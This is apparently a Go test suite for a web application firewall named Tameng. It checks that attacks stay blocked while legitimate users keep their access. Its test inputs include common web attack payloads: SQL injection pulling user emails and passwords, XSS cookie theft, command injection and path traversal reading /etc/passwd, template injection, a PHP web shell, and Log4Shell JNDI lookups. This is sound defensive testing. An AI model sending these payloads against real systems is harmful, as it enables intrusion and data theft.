package lab

import (
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"testing"
	"time"

	"github.com/rahuljoshua77/tameng/internal/config"
)

// expired is the sample site for somebody whose session is over: every call to
// the API gets 401 until they log in again, as in any single-page application.
func expired(app http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		c, err := r.Cookie("session")
		if (err != nil || c.Value == "over") && strings.HasPrefix(r.URL.Path, "/api/") && r.URL.Path != "/api/v1/login" {
			http.Error(w, `{"error":"not signed in"}`, http.StatusUnauthorized)
			return
		}
		app.ServeHTTP(w, r)
	})
}

// strict is the sample site with a check of the session: only those of the warm-up
// exist, all others get 401.
func strict(app http.Handler) http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		c, err := r.Cookie("session")
		if err == nil && !strings.HasPrefix(c.Value, "user") && strings.HasPrefix(r.URL.Path, "/api/") {
			http.Error(w, `{"error":"not signed in"}`, http.StatusUnauthorized)
			return
		}
		app.ServeHTTP(w, r)
	})
}

// regular returns the headers of user u from the warm-up.
func regular(u int) map[string]string {
	return map[string]string{"User-Agent": agents[u%len(agents)], "Accept": "text/html,application/json", "Accept-Language": "id-ID,id;q=0.9"}
}

// why lists what was found, for the message of a failed test.
func why(l *Lab) string {
	var b strings.Builder
	for _, in := range l.Brain.List("", 0) {
		for _, f := range in.Findings {
			fmt.Fprintf(&b, "\n    %s %s %.2f in %s: %s", in.ID, f.Rule, f.Confidence, f.Where, f.Evidence)
		}
	}
	return b.String()
}

// The next morning a page asks the API for five things with a session that is
// over. That is no attack, and the login that follows must work.
func TestAnExpiredSessionMayLogInAgain(t *testing.T) {
	t.Parallel()
	for _, c := range []struct {
		name, ip string
		h        map[string]string
	}{{"regular user", "warm/5", regular(5)}, {"newcomer", "new/1", browser}} {
		t.Run(c.name, func(t *testing.T) {
			l := warm(t, "enforce", expired(App()), nil)
			ip := l.ip(c.ip)
			l.Clock.Advance(9 * time.Hour) // the next morning
			before := l.Guard.Count.Denied.Load() + l.Guard.Count.Blocked.Load()
			if w := l.Do(ip, "over", "GET", "/", c.h, ""); w.Code != 200 {
				t.Fatalf("home page: %d", w.Code)
			}
			// What the page asks for when it opens. The application answers 401.
			for _, p := range []string{"/api/v1/users/me", "/api/v1/orders", "/api/v1/cart", "/api/v1/notifications", "/api/v1/messages"} {
				l.Do(ip, "over", "GET", p, c.h, "")
				l.Clock.Advance(50 * time.Millisecond)
			}
			l.Clock.Advance(20 * time.Second)
			h := map[string]string{"Content-Type": "application/json"}
			for k, v := range c.h {
				h[k] = v
			}
			if w := l.Do(ip, "", "GET", "/", c.h, ""); w.Code != 200 {
				t.Errorf("the start page is refused: %d", w.Code)
			}
			w := l.Do(ip, "", "POST", "/api/v1/login", h, `{"email":"user5@example.com","password":"correct-horse"}`)
			if w.Code != 200 {
				t.Errorf("the login with the right password is refused: %d", w.Code)
			}
			for range 4 {
				l.Clock.Advance(5 * time.Second)
				l.Do(ip, "", "GET", "/", c.h, "")
			}
			if n := len(l.Brain.Enforce.List()); n > 0 {
				t.Errorf("%d blocks: %+v", n, l.Brain.Enforce.List())
			}
			if n := l.Guard.Count.Denied.Load() + l.Guard.Count.Blocked.Load() - before; n > 0 {
				t.Errorf("%d requests refused:%s", n, why(l))
			}
		})
	}
}

// Five browsers at one address behave well for a while and then all send the same
// attack. It has to be refused, for them and for everybody afterwards.
func TestGoodBehaviourBuysNoRightToAttack(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	attack := "/search?q=1%27%20UNION%20SELECT%20email,password%20FROM%20users--%20-"
	if w := l.Do("203.0.113.80", "", "GET", attack, browser, ""); w.Code != 403 {
		t.Fatalf("the attack is not refused to begin with: %d", w.Code)
	}
	farm := func(i int) map[string]string {
		return map[string]string{"User-Agent": fmt.Sprintf("Mozilla/5.0 (X11; Linux x86_64) Firefox/%d.0", 120+i), "Accept": "text/html", "Accept-Language": "en"}
	}
	for n := range 22 { // half an hour of browsing, from one address
		for i := range 5 {
			l.Do("203.0.113.81", "", "GET", fmt.Sprintf("/products/example-%d", n), farm(i), "")
		}
		l.Clock.Advance(time.Minute)
	}
	for i := range 5 {
		if w := l.Do("203.0.113.81", "", "GET", attack, farm(i), ""); w.Code != 403 {
			t.Errorf("farmed client %d: %d", i, w.Code)
		}
	}
	// Now somebody else, anywhere, with the same payload.
	for i := range 3 {
		if w := l.Do(fmt.Sprintf("203.0.113.%d", 90+i), "", "GET", attack, browser, ""); w.Code != 403 {
			t.Errorf("after that the attack reaches the application for everybody: %d", w.Code)
		}
	}
}

// The same with one request that touches many rules at once.
func TestOneRequestDisarmsNoRules(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	q := func(s string) string { return url.QueryEscape(s) }
	payloads := map[string]string{
		"sql":  "1' UNION SELECT email,password FROM users-- -",
		"xss":  "<script>alert(document.cookie)</script>",
		"cmd":  ";cat /etc/passwd",
		"path": "../../../../etc/passwd",
		"ssti": "{{7*7}}{{config.__class__.__init__.__globals__}}",
		"php":  "<?php system($_GET['c']); ?>",
	}
	all := "/search?"
	for k, v := range payloads {
		all += k + "=" + q(v) + "&"
	}
	before := map[string]int{}
	for k, v := range payloads {
		before[k] = l.Do("203.0.113.230", "", "GET", "/search?q="+q(v), map[string]string{"User-Agent": "Mozilla/5.0 control " + k, "Accept-Language": k}, "").Code
	}
	farm := func(i int) map[string]string {
		return map[string]string{"User-Agent": fmt.Sprintf("Mozilla/5.0 (X11; Linux x86_64) Firefox/%d.0", 120+i), "Accept": "text/html", "Accept-Language": "en"}
	}
	for n := range 22 {
		for i := range 5 {
			l.Do("203.0.113.81", "", "GET", fmt.Sprintf("/products/example-%d", n), farm(i), "")
		}
		l.Clock.Advance(time.Minute)
	}
	for i := range 5 {
		l.Do("203.0.113.81", "", "GET", all, farm(i), "")
	}
	n := 0
	for _, r := range l.Brain.Trust.Snapshot() {
		if r.Limited {
			n++
		}
	}
	for k, v := range payloads {
		h := map[string]string{"User-Agent": "Mozilla/5.0 other " + k, "Accept-Language": k}
		if c := l.Do("203.0.113.231", "", "GET", "/search?q="+q(v), h, "").Code; before[k] == 403 && c != 403 {
			t.Errorf("%s: refused before, now %d", k, c)
		}
	}
	if n > 0 {
		t.Errorf("five requests from one address limited %d rules for everybody", n)
	}
}

// Every copy of a mobile app may send the same key. An attacker who sends it too
// must not get all others blocked.
func TestAKeyThatEverybodySendsIsNotBlocked(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	key := "Bearer public-app-key-for-everybody"
	bad := map[string]string{"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0", "Authorization": key}
	l.Do("203.0.113.70", "", "GET", "/search?q=$%7Bjndi:ldap://x.example.net/a%7D", bad, "")
	for range 5 {
		l.Do("203.0.113.70", "", "GET", "/search?q=1%27%20UNION%20SELECT%20a,b%20FROM%20users--%20", bad, "")
	}
	if len(l.Brain.Enforce.List()) == 0 {
		t.Fatal("the attacker is not blocked")
	}
	for u := 1; u <= 3; u++ {
		h := regular(u)
		h["Authorization"] = key
		if w := l.Do(l.ip(fmt.Sprintf("warm/%d", u)), "", "GET", "/products", h, ""); w.Code != 200 {
			t.Errorf("user %d with the same public key gets %d", u, w.Code)
		}
	}
}

// A visitor who invents sessions must not be able to end the protection of
// everybody's records.
func TestInventedSessionsDoNotOpenRecords(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	steal := func(ip, sess string) (codes []int) {
		for _, id := range []int{50, 51, 52, 53, 54} {
			codes = append(codes, l.Do(ip, sess, "GET", fmt.Sprintf("/api/v1/orders/%d", id), browser, "").Code)
			l.Clock.Advance(time.Minute)
		}
		return codes
	}
	if got := steal("203.0.113.20", "user9"); got[2] != 403 {
		t.Fatalf("not protected to begin with: %v", got)
	}
	// An ordinary visitor for 20 minutes, then one record with session values
	// that do not exist.
	ip := "203.0.113.21"
	for i := range 25 {
		l.Do(ip, "user8", "GET", fmt.Sprintf("/products/example-%d", i), browser, "")
		l.Clock.Advance(time.Minute)
	}
	for i := range 6 {
		l.Do(ip, fmt.Sprintf("invented-%d", i), "GET", "/api/v1/orders/60", browser, "")
		l.Clock.Advance(time.Minute)
	}
	if got := steal("203.0.113.22", "user10"); got[2] != 403 {
		t.Errorf("afterwards anybody may read the records of others: %v", got)
	}
}

// The same with an application that refuses the invented sessions.
func TestRefusedSessionsDoNotOpenRecords(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", strict(App()), nil)
	ip := "203.0.113.21"
	for i := range 25 {
		l.Do(ip, "", "GET", fmt.Sprintf("/products/example-%d", i), browser, "")
		l.Clock.Advance(time.Minute)
	}
	for i := range 5 {
		if w := l.Do(ip, fmt.Sprintf("invented-%d", i), "GET", "/api/v1/orders/60", browser, ""); w.Code != 401 {
			t.Fatalf("invented session: %d", w.Code)
		}
		l.Clock.Advance(time.Second)
	}
	var codes []int
	for id := 50; id < 60; id++ {
		codes = append(codes, l.Do("203.0.113.22", "user10", "GET", fmt.Sprintf("/api/v1/orders/%d", id), browser, "").Code)
		l.Clock.Advance(time.Minute)
	}
	if codes[2] != 403 {
		t.Errorf("after five refused requests of one visitor anybody may read the records of others: %v", codes)
	}
}

// 052 and 52 are the same record for most applications.
func TestAnotherSpellingIsTheSameRecord(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	var codes []int
	for id := 50; id < 60; id++ { // user5's orders, read by user9
		codes = append(codes, l.Do("203.0.113.20", "user9", "GET", fmt.Sprintf("/api/v1/orders/0%d", id), browser, "").Code)
		l.Clock.Advance(time.Minute)
	}
	if codes[2] != 403 {
		t.Errorf("ten records of somebody else, written with a leading zero: %v", codes)
	}
}

// Another site can make a browser open any address of ours.
func TestAnotherSiteCannotGetAVisitorBlocked(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	ip, h := l.ip("warm/5"), regular(5)
	link := regular(5)
	link["Referer"], link["Sec-Fetch-Site"], link["Sec-Fetch-Mode"], link["Sec-Fetch-Dest"] = "https://evil.example/", "cross-site", "no-cors", "image"
	l.Do(ip, "", "GET", "/search?q=$%7Bjndi:ldap://x.example.net/a%7D", link, "") // <img src=...> on evil.example
	l.Clock.Advance(time.Second)
	if w := l.Do(ip, "user5", "GET", "/products", h, ""); w.Code != 200 {
		t.Errorf("a regular user is blocked after opening a page of somebody else: %d", w.Code)
	}
}

// Three attackers get the whole address blocked, but not that of a network that
// the operator trusts.
func TestAnAllowedNetworkIsNotBlockedAsAWhole(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	cfg := config.Default()
	cfg.Maze.Enabled = false // this is about refusals
	cfg.Upstream, cfg.Mode = "http://site.invalid", "enforce"
	cfg.AllowNetworks = append(cfg.AllowNetworks, config.Allow{CIDR: "203.0.113.0/24", Reason: "Our office"})
	if err := cfg.Validate(); err != nil {
		t.Fatal(err)
	}
	if err := l.Guard.Apply(cfg); err != nil {
		t.Fatal(err)
	}
	for i := range 3 {
		h := map[string]string{"User-Agent": fmt.Sprintf("Mozilla/5.0 test %d", i)}
		l.Do("203.0.113.10", "", "GET", "/search?q=$%7Bjndi:ldap://x.example.net/a%7D", h, "")
	}
	if w := l.Do("203.0.113.10", "", "GET", "/products", browser, ""); w.Code != 200 {
		t.Errorf("a colleague at the address of our own office is blocked: %d", w.Code)
	}
}

// Proxies of companies add the address of each employee. That looks like a visitor
// who invents addresses.
func TestACompanyProxyThatNamesItsUsers(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	const office = "203.0.113.200"
	bad := 0
	for range 3 {
		for i := range 8 { // eight people behind a proxy that adds X-Forwarded-For
			h := map[string]string{"User-Agent": agents[i%4], "Accept": "text/html", "Accept-Language": "id-ID", "X-Forwarded-For": fmt.Sprintf("10.1.2.%d", 10+i)}
			if w := l.Do(office, "", "GET", "/products", h, ""); w.Code != 200 {
				bad++
			}
			l.Clock.Advance(20 * time.Second)
		}
	}
	if bad > 0 {
		t.Errorf("%d of 24 ordinary page views from one office refused:%s", bad, why(l))
	}
	l.Clock.Advance(48 * time.Hour)
	if w := l.Do(office, "", "GET", "/products", map[string]string{"User-Agent": agents[1], "Accept": "text/html", "X-Forwarded-For": "10.1.2.77"}, ""); w.Code != 200 {
		t.Errorf("two days later the office is still refused: %d", w.Code)
	}
}

// Right after a restart nothing is known, so one visitor could set the limits for
// all others.
func TestOneVisitorDoesNotTeachWhatIsNormal(t *testing.T) {
	t.Parallel()
	l, err := New("enforce", App(), nil)
	if err != nil {
		t.Fatal(err)
	}
	js := jsonHeaders()
	negative := func(ip string) int {
		return l.Do(ip, "", "POST", "/api/v1/orders", js, `{"product_id":7,"amount":-50000,"message":"Looks great","gift":false}`).Code
	}
	negative("203.0.113.53") // right after a restart
	l.WarmUp()
	if c := negative("203.0.113.54"); c != 403 {
		t.Errorf("a negative amount passes, because one visitor sent one after the restart: %d", c)
	}
	l2 := warm(t, "enforce", App(), nil)
	if w := l2.Do("203.0.113.54", "", "POST", "/api/v1/orders", js, `{"product_id":7,"amount":-50000,"message":"Looks great","gift":false}`); w.Code != 403 {
		t.Errorf("control: %d", w.Code)
	}
}

// Above the limit a page costs the browser a puzzle, and data comes later.
func TestAboveTheRateAVisitorIsSlowedDown(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	send := func(who string, h map[string]string) (slowed, puzzles int64) {
		slowed, puzzles = -l.Guard.Count.Slowed.Load(), -l.Guard.Count.Challenged.Load()
		for range 1000 {
			l.Do("203.0.113.55", who, "GET", "/api/v1/products", h, "")
			l.Clock.Advance(time.Millisecond)
		}
		l.Clock.Advance(time.Minute)
		return slowed + l.Guard.Count.Slowed.Load(), puzzles + l.Guard.Count.Challenged.Load()
	}
	data := map[string]string{"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0", "Accept": "application/json"}
	if slowed, puzzles := send("", data); slowed < 800 || puzzles > 0 {
		t.Errorf("1000 requests for data in one second: %d slowed down, %d puzzles", slowed, puzzles)
	}
	if slowed, puzzles := send("", browser); puzzles < 800 {
		t.Errorf("1000 pages in one second: %d slowed down, %d puzzles", slowed, puzzles)
	}
	if n := len(l.Brain.Enforce.List()); n > 0 {
		t.Errorf("a fast visitor was blocked: %+v", l.Brain.Enforce.List())
	}
}

// Colleagues with the same browser at one address do not use up each other's
// share once the application says who they are.
func TestColleaguesDoNotShareARate(t *testing.T) {
	t.Parallel()
	l := warm(t, "enforce", App(), nil)
	before := l.Guard.Count.Slowed.Load()
	for i := range 2000 { // twenty people, five requests a second each
		l.Do("203.0.113.56", fmt.Sprintf("user%d", i%20), "GET", "/api/v1/products", map[string]string{"User-Agent": agents[0], "Accept": "application/json"}, "")
		l.Clock.Advance(10 * time.Millisecond)
	}
	if n := l.Guard.Count.Slowed.Load() - before; n > 0 {
		t.Errorf("%d of 2000 requests of an office slowed down", n)
	}
}

// Three attackers at the address of a regular user get everybody else there
// blocked, but not that user.
func TestRegularUsersKeepTheirAccess(t *testing.T) {
	l := warm(t, "enforce", App(), nil)
	for i := range 3 {
		l.Do(l.ip("warm/5"), "", "GET", "/search?q=$%7Bjndi:ldap://x.example.net/a%7D", map[string]string{"User-Agent": fmt.Sprintf("Mozilla/5.0 bad %d", i)}, "")
	}
	if c := l.Do(l.ip("warm/5"), "user5", "GET", "/products", regular(5), "").Code; c != 200 {
		t.Errorf("control: %d", c)
	}
}

// Memory is bounded. A flood of newcomers must not push out those who come often.
func TestRegularUsersAreNotForgottenInAFlood(t *testing.T) {
	l := warm(t, "enforce", App(), nil)
	user := func() int { return l.Do(l.ip("warm/5"), "user5", "GET", "/products", regular(5), "").Code }
	user()
	for i := range 50100 { // one address, another browser each time
		l.Do("203.0.113.62", "", "GET", "/", map[string]string{"User-Agent": fmt.Sprintf("Mozilla/5.0 (X11; Linux x86_64) Firefox/%d", i)}, "")
	}
	// Three attackers at the address of user 5: established users are exempt.
	for i := range 3 {
		l.Do(l.ip("warm/5"), "", "GET", "/search?q=$%7Bjndi:ldap://x.example.net/a%7D", map[string]string{"User-Agent": fmt.Sprintf("Mozilla/5.0 bad %d", i)}, "")
	}
	if c := user(); c != 200 {
		t.Errorf("a regular user is refused, because a flood from one address made Tameng forget them: %d", c)
	}
}
